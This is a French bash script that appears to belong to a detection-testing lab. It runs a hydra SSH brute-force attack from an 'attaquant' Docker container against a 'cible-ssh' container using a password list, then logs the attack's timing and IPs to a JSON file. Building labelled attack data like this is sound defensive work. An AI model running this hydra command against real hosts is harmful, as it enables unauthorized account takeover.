#!/bin/bash
# Scénario 2 : force brute SSH (hydra) depuis l'attaquant vers cible-ssh.
# Enregistre l'attaque dans donnees_test/attaques.json (format commun).

# --- Paramètres ---
CIBLE="cible-ssh"
ATTAQUANT="attaquant"
UTILISATEUR="victime"
COMPOSE="infra/docker-compose.yml"
FICHIER_ATTAQUES="donnees_test/attaques.json"
LISTE="attaques/mots_de_passe.txt"

# --- Récupérer les IP automatiquement ---
IP_ATTAQUANT=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$ATTAQUANT")
IP_CIBLE=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$CIBLE")

# --- Horodatage de début (UTC) ---
DEBUT=$(date -u +"%Y-%m-%dT%H:%M:%S.%3NZ")
ID_ATTAQUE="ATK-$(date -u +"%Y%m%d-%H%M%S")"

echo "=================================================="
echo "Scénario    : force brute SSH (hydra)"
echo "ID attaque  : $ID_ATTAQUE"
echo "Attaquant   : $IP_ATTAQUANT"
echo "Cible       : $CIBLE ($IP_CIBLE) — utilisateur $UTILISATEUR"
echo "Début (UTC) : $DEBUT"
echo "=================================================="

# --- Copier la liste dans l'attaquant, puis lancer hydra ---
docker compose -f "$COMPOSE" cp "$LISTE" "$ATTAQUANT":/tmp/mdp.txt
docker compose -f "$COMPOSE" exec -T "$ATTAQUANT" \
    hydra -l "$UTILISATEUR" -P /tmp/mdp.txt -t 4 ssh://"$CIBLE"

# --- Horodatage de fin (UTC) ---
FIN=$(date -u +"%Y-%m-%dT%H:%M:%S.%3NZ")
echo "=================================================="
echo "Fin (UTC)   : $FIN"
echo "=================================================="

# --- Enregistrer l'attaque dans le fichier JSON ---
jq --arg id "$ID_ATTAQUE" \
   --arg sc "brute_force_ssh" \
   --arg outil "hydra" \
   --arg src "$IP_ATTAQUANT" \
   --arg dst "$IP_CIBLE" \
   --arg deb "$DEBUT" \
   --arg fin "$FIN" \
   '. += [{id_attaque:$id, scenario:$sc, outil:$outil, ip_source:$src, ip_cible:$dst, debut:$deb, fin:$fin}]' \
   "$FICHIER_ATTAQUES" > /tmp/attaques.tmp && mv /tmp/attaques.tmp "$FICHIER_ATTAQUES"

echo "Attaque enregistrée dans $FICHIER_ATTAQUES"
